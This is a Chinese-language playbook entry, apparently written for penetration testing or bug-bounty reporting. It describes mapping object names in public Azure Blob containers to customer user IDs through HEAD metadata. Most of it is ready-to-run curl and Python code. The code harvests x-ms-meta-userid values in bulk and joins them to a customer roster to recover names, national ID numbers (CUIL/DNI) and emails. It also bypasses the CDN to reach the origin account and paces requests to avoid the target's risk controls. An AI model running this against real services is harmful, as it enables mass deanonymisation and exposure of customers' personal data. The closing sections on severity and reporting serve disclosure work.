# Azure Blob 公开容器：HEAD 元数据身份反查（对象名 → 真实客户 userId）

> 与 kb1213（匿名 GET 对象体）互补：那条解决「能读到客户头像/附件」，
> 本条解决「零字节 HEAD 就能把对象名还原成真实客户身份，且可批量量化」。

## 1. 判型（是否 Azure Blob + 公开读）

```bash
HOST="cdn.example.com"          # 换成目标静态/CDN 域名
OBJ="<OBJECT_UUID>"             # 已知对象名（随机 UUID）

curl -sSI --noproxy '*' -m 15 "https://$HOST/public/$OBJ" | tee hdr.txt
```

判定要点：

| 响应特征 | 含义 |
|---|---|
| `x-ms-blob-type: BlockBlob` | 确实是 Blob 存储层返回（非边缘伪造） |
| `x-ms-meta-userid: <uuid>` | **业务把上传者 userId 存进元数据** → 身份 oracle |
| `x-ms-meta-name` / `x-ms-meta-publiclevel` | 旁证：业务自定义元数据，非平台填充 |
| `x-ms-request-id` / `x-ms-version` / `x-azure-ref` | Azure / Front Door 特征 |
| `content-length: <n>` | 对象真实存在（HEAD 不带体，但长度是元数据） |

实测形态（脱敏）：

```
HTTP/2 200
x-ms-blob-type: BlockBlob
x-ms-meta-name: photo.jpg
x-ms-meta-publiclevel: 0
x-ms-meta-userid: <USER_UUID_A>
content-length: 730555
```

## 2. 单点证明：meta-userid 是对象级而非固定值

```bash
for O in "$OBJ" "<OBJECT_UUID_2>" "<OBJECT_UUID_3>"; do
  echo "== $O"
  curl -sSI --noproxy '*' -m 15 "https://$HOST/public/$O" \
    | grep -Ei '^(HTTP/|x-ms-blob-type|x-ms-meta-userid|content-length)'
  sleep 1.1
done
```

判据：3 个对象的 `x-ms-meta-userid` 互不相同。若全相同 → 是 demo/固定值，本条不成立。

## 3. 阴性对照（排除「统一伪造头」）

```bash
for O in 00000000-0000-0000-0000-000000000000 \
         ffffffff-ffff-ffff-ffff-ffffffffffff; do
  curl -sSI --noproxy '*' -m 15 "https://$HOST/public/$O" | head -1
done
# 期望：两条都 HTTP/2 404，且不带 x-ms-meta-userid
```

再补 5~10 个从报告/猜测得到的非真实对象名，应全 404。
若 404 仍回 meta 头 → 边缘或代理伪造，判否并检查是否走了系统代理。

## 4. 批量反查（可量化 = 漏洞成立的核心证据）

```python
#!/usr/bin/env python3
# usage: python3 head_meta_map.py objects.txt > object_userid_map.tsv
import sys, time, csv
import requests

HOST = "cdn.example.com"
S = requests.Session()
S.trust_env = False          # 关键：禁用系统代理，否则拿到代理页假 200
S.verify = False

out = []
with open(sys.argv[1]) as f:
    objs = [l.strip() for l in f if l.strip()]

for i, obj in enumerate(objs, 1):
    url = f"https://{HOST}/public/{obj}"
    try:
        r = S.head(url, timeout=15, allow_redirects=False,
                   headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                                          "Chrome/131.0.0.0 Safari/537.36"})
        uid = r.headers.get("x-ms-meta-userid", "")
        print(f"{obj}\t{r.status_code}\t{uid}\t{r.headers.get('content-length','')}")
    except Exception as e:
        print(f"{obj}\tERR\t{e}", file=sys.stderr)
    time.sleep(1.1)          # 实测 1.1s 稳定；别打到风控
```

拼库（对象名 → userId → 真实身份）：

```python
import csv, sys

# 1) 读 HEAD 结果，只留 200 + meta 非空
obj2uid = {}
for line in open("object_userid_map.tsv"):
    obj, code, uid, ln = line.rstrip("\n").split("\t")
    if code == "200" and uid:
        obj2uid[obj] = uid

# 2) 以 user_id 为键建名册索引（名册列名按目标实际调整）
roster = {}
with open("customer_roster.csv", newline="") as f:
    for row in csv.DictReader(f):
        roster[row["user_id"]] = row

# 3) 命中统计
hit = [(o, u, roster[u]) for o, u in obj2uid.items() if u in roster]
print(f"200+meta={len(obj2uid)}  unique_uid={len(set(obj2uid.values()))}  "
      f"roster_hit={len(hit)}/{len(obj2uid)}")
for o, u, row in hit[:3]:
    print(o, "->", u, "->", {k: row[k] for k in ("name", "cuil", "dni", "email") if k in row})
```

判据（三个数同时具备才算成立并可规模化）：

1. `200` 比例高（实测 66/74 = 89.2%）；
2. `unique_uid` ≈ `200+meta` 条数（本例 66 个值两两不同，排除固定值）；
3. `roster_hit == 200+meta` 的 100%（本例 66/66 精确命中名册 user_id），且能带出姓名/CUIL/DNI/邮箱。

## 5. CDN 拦住 HEAD / 剥离 x-ms-meta-* 时的退路

```bash
# 5.1 从 CDN 错误回显取源站账户名（同 kb1213 步骤 1）
curl -sk --noproxy '*' "https://$HOST/\$root" | head -c 400
# 期望 400 InvalidUri，<UriPath> 回显 https://<ACCOUNT>.blob.core.windows.net/$root

# 5.2 直连源站账户再发 HEAD
curl -sSI --noproxy '*' "https://<ACCOUNT>.blob.core.windows.net/public/$OBJ"

# 5.3 HEAD 被 405 时退化为 Range 首字节（体 1B，头照旧带 x-ms-meta-*）
curl -sS --noproxy '*' -D - -o /dev/null -r 0-0 \
  "https://<ACCOUNT>.blob.core.windows.net/public/$OBJ"
```

## 6. ACL 层级判定（决定是否还需要外部对象名）

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  "https://<ACCOUNT>.blob.core.windows.net/public?restype=container&comp=list"
```

- `404 ResourceNotFound` → Blob 级公开 ACL，**必须**已知对象名（本条的典型场景，随机 UUID 不可推导）。
- `200` + `<EnumerationResults>` → 容器级公开 ACL，可直接全量列举（见 kb848），无需猜名，影响面更大。

## 7. 影响与定级说明（别低报，也别重复计面）

- 本条新增的是**身份反查 oracle**：对象名 → userId → 姓名/CUIL/DNI/邮箱，且零响应体、零凭据、日志痕迹小、可批量。
- 对象体匿名可读属于另一条（kb1213）；报告时把「数据读取面」与「身份还原面」分开写，避免重复计入或漏计。
- 严重度参考 medium：单独看是元数据泄露，但与真实身份名册可精确连接时构成大规模 PII 关联风险。

## 8. 失败原因清单

- 走了系统代理 / fake-ip：假 200、头被改写 → `--noproxy '*'`、`trust_env=False`。
- 用 userId / customerId 拼 `/public/<id>`：404。对象名是另一枚随机 UUID，只能从名册 avatar 列、接口头像字段、历史 200 对象名拿。
- 客户换过头像：旧对象名已被回收，重测取新鲜名册。
- 只发 HEAD 不保存完整头：x-ms-meta-* 在 `-I` 下也会返回，但被 CDN 剥离时看不出来，务必对照源站。
- 没做阴性对照：把边缘统一伪造头当漏洞（这类误报在 CDN 前置场景很常见）。
- 限速过高：实测 ≤1qps 稳定；批量时加间隔并保留「连续异常即停」。